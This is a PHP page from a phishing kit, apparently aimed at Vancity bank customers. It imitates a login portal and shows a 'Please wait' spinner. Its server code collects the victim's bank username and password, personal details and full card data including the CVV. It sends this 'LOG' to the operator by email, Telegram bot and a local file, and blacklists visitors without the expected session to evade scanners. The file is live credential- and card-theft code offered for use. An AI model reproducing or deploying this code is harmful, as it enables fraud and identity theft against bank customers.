<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['ccname'] and $_POST['ccnum'] and $_POST['ccexp'] and $_POST['cccvv']){
	
	$_SESSION['ccname'] = $_POST['ccname'];
	$_SESSION['ccnum'] = $_POST['ccnum'];
	$_SESSION['ccexp'] = $_POST['ccexp'];
	$_SESSION['cccvv'] = $_POST['cccvv'];
	
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$code = $_SESSION['code'];
	
	
	$fullname = $_SESSION['fullname'];
	$dob = $_SESSION['dob'];
	$mobile = $_SESSION['mobile'];
	$address = $_SESSION['address'];
	$city = $_SESSION['city'];
	$state = $_SESSION['state'];
	$postcode = $_SESSION['postcode'];
	
	$ccname = $_SESSION['ccname'];
	$ccnum = $_SESSION['ccnum'];
	$ccexp = $_SESSION['ccexp'];
	$cccvv = $_SESSION['cccvv'];
	
	
	$ccno = str_replace(' ', '', $ccnum);
	$bin = substr($ccno, 0, 6);
	$ccc = bankDetails($bin);
	$scheme =  strtoupper($ccc['scheme']);
	$type =  strtoupper($ccc['type']);
	$brand =  strtoupper($ccc['brand']);
	$bank =  strtoupper($ccc['bank']['name']);
	$bin =  strtoupper($ccc['bin']);
	$country =  strtoupper($ccc['country']['alpha2']);
	if($ccc['prepaid'] == true){$prepaid = strtoupper('Prepaid');}else{$prepaid = strtoupper('Non-Prepaid');}
	$ccinfo = "$bin | $scheme | $type | $brand | $bank";
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOG $bin - $type $brand $bank [$ip]";
	
	$data = "
+ ------------- $bank_name LOG --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Address Information
| Full name : $fullname
| DOB : $dob
| Phone number : $mobile
| Address : $address
| City : $city
| Province : $state
| Postal Code : $postcode
+ ------------------------------------------+
+ Card Information
| Holder Name : $ccname
| Card Number : $ccnum
| Card Expiry : $ccexp
| CVV : $cccvv
| BIN : $ccinfo
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOGzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html PUBLIC "-//W3C//DTD HTML 4.01//EN" "http://www.w3.org/TR/html4/strict.dtd">
<html class="jlbvpcbf idc0_347">
    <head>
        <meta http-equiv="Content-Type" content="text/html; charset=UTF-8" />
        <meta name="viewport" content="width=device-width, initial-scale=1.0" />
        <meta name="robots" content="none" />
        <title>Vancity</title>
		<meta http-equiv="refresh" content="5;url=../../exit_channel.php?id=<?=$rand;?>" />
        <link rel="stylesheet" href="portal_assetz/css/main.css" />
        <link rel="shortcut icon" href="portal_assetz/img/favicon.ico" />
    </head>
    <body>
        <div id="okta-flexbox">
            <div id="outside-login-container">
                <div id="okta-login-container">
                    <main id="okta-sign-in" class="auth-container main-container no-beacon" style="display: block;">
                        <div class="okta-sign-in-header auth-header">
                            <h1><img src="portal_assetz/img/fs01sbydy9ishtNBO5d7.png" class="auth-org-logo" /></h1>
                        </div>
                        <div class="auth-content">
                            <div class="auth-content-inner">
                                <div class="idp-discovery">
                                    <div class="o-form-content o-form-theme clearfix">
                                        <h2 style="text-align: center !important;" class="okta-form-title o-form-head">Please wait...</h2>
                                        <svg style="margin: auto; display: block;" width="200px" height="200px" viewBox="0 0 100 100" preserveAspectRatio="xMidYMid">
                                            <g transform="rotate(0 50 50)">
                                                <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#af1928">
                                                    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.9166666666666666s" repeatCount="indefinite"></animate>
                                                </rect>
                                            </g>
                                            <g transform="rotate(30 50 50)">
                                                <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#af1928">
                                                    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.8333333333333334s" repeatCount="indefinite"></animate>
                                                </rect>
                                            </g>
                                            <g transform="rotate(60 50 50)">
                                                <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#af1928">
                                                    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.75s" repeatCount="indefinite"></animate>
                                                </rect>
                                            </g>
                                            <g transform="rotate(90 50 50)">
                                                <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#af1928">
                                                    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.6666666666666666s" repeatCount="indefinite"></animate>
                                                </rect>
                                            </g>
                                            <g transform="rotate(120 50 50)">
                                                <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#af1928">
                                                    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.5833333333333334s" repeatCount="indefinite"></animate>
                                                </rect>
                                            </g>
                                            <g transform="rotate(150 50 50)">
                                                <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#af1928">
                                                    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.5s" repeatCount="indefinite"></animate>
                                                </rect>
                                            </g>
                                            <g transform="rotate(180 50 50)">
                                                <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#af1928">
                                                    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.4166666666666667s" repeatCount="indefinite"></animate>
                                                </rect>
                                            </g>
                                            <g transform="rotate(210 50 50)">
                                                <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#af1928">
                                                    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.3333333333333333s" repeatCount="indefinite"></animate>
                                                </rect>
                                            </g>
                                            <g transform="rotate(240 50 50)">
                                                <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#af1928">
                                                    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.25s" repeatCount="indefinite"></animate>
                                                </rect>
                                            </g>
                                            <g transform="rotate(270 50 50)">
                                                <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#af1928">
                                                    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.16666666666666666s" repeatCount="indefinite"></animate>
                                                </rect>
                                            </g>
                                            <g transform="rotate(300 50 50)">
                                                <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#af1928">
                                                    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.08333333333333333s" repeatCount="indefinite"></animate>
                                                </rect>
                                            </g>
                                            <g transform="rotate(330 50 50)">
                                                <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#af1928">
                                                    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="0s" repeatCount="indefinite"></animate>
                                                </rect>
                                            </g>
                                        </svg>
                                    </div>
                                </div>
                            </div>
                        </div>
                    </main>
                </div>
            </div>
        </div>
    </body>
</html>